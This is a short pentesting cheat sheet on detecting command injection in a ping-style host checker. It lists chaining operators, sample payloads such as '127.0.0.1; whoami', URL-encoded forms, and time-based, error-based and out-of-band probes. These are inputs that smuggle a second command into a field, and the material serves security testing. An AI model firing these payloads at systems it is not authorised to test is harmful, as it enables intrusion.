# ================================
# 1. Detection Concept
# ================================

Command Injection is detected by appending commands to user input.
If the output changes from expected behavior → vulnerability exists.


# ================================
# 2. Example (Host Checker)
# ================================

Input:
127.0.0.1

Backend Command:
ping -c 1 127.0.0.1

Test Payload:
127.0.0.1; whoami

Executed:
ping -c 1 127.0.0.1; whoami

Output:
www-data

→ Command Injection Confirmed


# ================================
# 3. Injection Operators
# ================================

;      → execute both commands
&&     → execute second if first succeeds
||     → execute second if first fails
|      → pipe output
&      → background execution

# Linux Only:
`cmd`
$(cmd)


# ================================
# 4. Example Payloads
# ================================

127.0.0.1; whoami
127.0.0.1 && id
127.0.0.1 | whoami
127.0.0.1 || whoami
127.0.0.1$(whoami)


# ================================
# 5. URL Encoding
# ================================

;    → %3b
&&   → %26%26
|    → %7c
\n   → %0a

Example:
127.0.0.1%3bwhoami


# ================================
# 6. OS Differences
# ================================

Linux:
; works

Windows CMD:
; may not work

PowerShell:
; works


# ================================
# 7. Detection Steps
# ================================

1. Identify input field
2. Guess backend command
3. Inject operator + command
4. Observe output


# ================================
# 8. Advanced Detection
# ================================

## Time-Based
; sleep 5

## Error-Based
; invalidcommand

## Out-of-Band
; ping <your-ip>


# ================================
# 9. Confirmation Signs
# ================================

- Extra command output appears
- Response delay observed
- Error message displayed
- External request received
